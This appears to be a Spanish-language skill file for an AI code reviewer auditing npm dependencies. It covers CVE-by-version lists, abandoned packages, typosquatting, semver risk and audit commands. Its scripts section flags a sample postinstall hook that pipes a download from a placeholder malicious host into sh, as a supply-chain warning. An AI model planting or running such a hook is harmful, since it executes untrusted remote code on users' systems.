# SKILL: DEPENDENCIES — Análisis de Dependencias npm

## Objetivo
Analizar `package.json` y `package-lock.json` para identificar dependencias con vulnerabilidades conocidas (CVEs), versiones desactualizadas, dependencias abandonadas o con problemas de supply chain.

---

## CHECKLIST DE ANÁLISIS

### 1. Estructura del package.json
```
□ ¿Existe package-lock.json o yarn.lock? (sin lockfile = riesgo de supply chain)
□ ¿Las versiones usan ^ o ~ apropiadamente o están pinadas?
□ ¿Hay dependencias en devDependencies que deberían estar en dependencies o viceversa?
□ ¿El campo "scripts" tiene comandos potencialmente peligrosos?
□ ¿Hay scripts postinstall de dependencias desconocidas?
```

### 2. CVEs y Vulnerabilidades Conocidas por Librería

#### LIBRERÍAS DE ALTO RIESGO HISTÓRICO (Node.js/npm)

**Procesamiento de datos:**
```
lodash < 4.17.21      → Prototype Pollution (CVE-2020-8203, CVE-2019-10744)
lodash < 4.17.19      → ReDoS, Command Injection
underscore < 1.12.1   → Arbitrary Code Execution
minimist < 1.2.6      → Prototype Pollution (CVE-2021-44906)
node-fetch < 2.6.7    → SSRF (CVE-2022-0235)
node-fetch < 3.1.1    → SSRF
axios < 0.21.2        → SSRF (CVE-2020-28168)
```

**Serialización:**
```
serialize-javascript < 3.1.0  → XSS / Code Injection (CVE-2020-7660)
js-yaml < 3.13.1              → Code Injection (CVE-2019-6286)
js-yaml < 3.14.1              → Prototype Pollution
xml2js < 0.5.0                → Prototype Pollution (CVE-2023-0842)
```

**Frameworks web:**
```
express < 4.19.2       → Open Redirect (CVE-2024-29041)
express < 4.17.3       → Varios fixes de seguridad
koa < 2.14.2           → Prototype Pollution
fastify < 4.10.0       → Verificar changelog
next.js < 13.4.20      → Various CVEs (verificar versión exacta)
next.js < 14.1.1       → SSRF (CVE-2024-34351)
```

**Autenticación:**
```
jsonwebtoken < 9.0.0   → Vulnerabilidades de verificación (CVE-2022-23529)
passport < 0.6.0       → Session fixation (CVE-2022-25896)
bcrypt < 5.0.0         → Verificar versión
```

**Template engines:**
```
ejs < 3.1.7            → RCE (CVE-2022-29078) — CRÍTICO
pug < 3.0.1            → RCE via prototype pollution
handlebars < 4.7.7     → Prototype Pollution, RCE
mustache — generalmente seguro
nunjucks < 3.2.3       → Path Traversal
```

**Utilidades:**
```
glob-parent < 5.1.2    → ReDoS (CVE-2020-28469)
path-parse < 1.0.7     → ReDoS (CVE-2021-23343)
trim < 0.0.3           → ReDoS (CVE-2020-7753)
browserslist < 4.16.5  → ReDoS (CVE-2021-23364)
ws < 8.17.1            → DoS (CVE-2024-37890)
```

**Bases de datos:**
```
sequelize < 6.29.0     → SQL Injection (varios CVEs)
mongoose < 7.5.3       → Prototype Pollution (verificar)
typeorm — verificar changelog por versión
```

**Multimedia / parsers:**
```
sharp — verificar CVEs de libvips subyacente
multer < 1.4.5-lts.1   → Verificar
formidable < 3.5.1     → Path Traversal (CVE-2022-29622)
```

### 3. Dependencias Abandonadas
```
SEÑALES DE ALERTA:
□ Última publicación en npm hace +2 años
□ Repositorio archivado en GitHub
□ 0 descargas semanales
□ Sin respuesta a issues de seguridad abiertos

EJEMPLOS HISTÓRICOS:
- request (deprecated oficialmente 2020)
- node-uuid (reemplazado por uuid)
- crypto (módulo nativo, no necesita npm package)
```

### 4. Typosquatting y Supply Chain
```
VERIFICAR nombres similares a librerías populares:
- cross-env vs crossenv
- lodash vs 1odash
- express vs expresss

SEÑALES DE RIESGO:
□ Paquete con < 100 descargas semanales en proyecto grande
□ Paquete con nombre muy similar a uno popular
□ Scripts postinstall en paquetes que no deberían tenerlos
□ Paquete publicado hace muy poco con muchas versiones
```

### 5. Riesgos en Scripts de npm
```javascript
// REVISAR en package.json scripts:
{
  "scripts": {
    "postinstall": "curl http://malicious.site/script | sh",  // CRÍTICO
    "prepare": "husky install",                                // OK
    "prestart": "node ./scripts/check-env.js"                  // Revisar script
  }
}
```

---

## ANÁLISIS DE VERSIONING

### Estrategia de versiones (semver):
```
^1.2.3  → Permite hasta 2.0.0 (MENOR + PATCH) — RIESGO MEDIO
~1.2.3  → Permite hasta 1.3.0 (solo PATCH) — RIESGO BAJO
1.2.3   → Versión exacta — RIESGO MÍNIMO (pero puede quedar desactualizada)
*       → Cualquier versión — RIESGO ALTO
latest  → Siempre la última — RIESGO ALTO en producción
```

### Recomendaciones por entorno:
```
Producción:  Usar versiones exactas o ~minor (permite solo patches)
Desarrollo:  ^major está bien para flexibilidad
CI/CD:       SIEMPRE lockfile commiteado (package-lock.json)
```

---

## FORMATO DE REPORTE

```
🟡 [ALTA] DEPENDENCIA VULNERABLE: [nombre]@[versión]
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
CVE:           CVE-XXXX-XXXXX
Tipo:          Prototype Pollution / RCE / XSS / etc.
Versión afect: < X.Y.Z
Versión segura: X.Y.Z (latest: X.Y.Z)

IMPACTO:
  [descripción del impacto]

FIX:
  npm update [paquete]
  # o en package.json:
  "[paquete]": "^X.Y.Z"

REFERENCIAS:
  https://nvd.nist.gov/vuln/detail/CVE-XXXX-XXXXX
  https://security.snyk.io/package/npm/[paquete]
```

---

## COMANDOS RECOMENDADOS AL USUARIO

Tras el análisis, recomendar ejecutar:
```bash
# Auditoría nativa de npm:
npm audit
npm audit --audit-level=high

# Actualizar dependencias con vulnerabilidades:
npm audit fix
npm audit fix --force  # ⚠️ Puede introducir breaking changes

# Ver versiones desactualizadas:
npm outdated

# Ver árbol de dependencias:
npm ls [paquete]
```
